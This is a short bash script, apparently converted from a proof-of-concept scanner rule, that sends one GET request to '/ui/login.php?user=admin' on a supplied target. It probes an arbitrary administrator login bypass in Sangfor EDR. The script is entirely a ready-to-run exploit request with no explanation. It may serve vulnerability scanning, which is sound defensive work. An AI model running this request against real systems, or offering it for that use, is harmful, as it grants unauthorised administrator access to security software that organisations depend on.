#!/bin/bash
# Converted from pocs\sangfor-edr-arbitrary-admin-login.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/ui/login.php?user=admin"
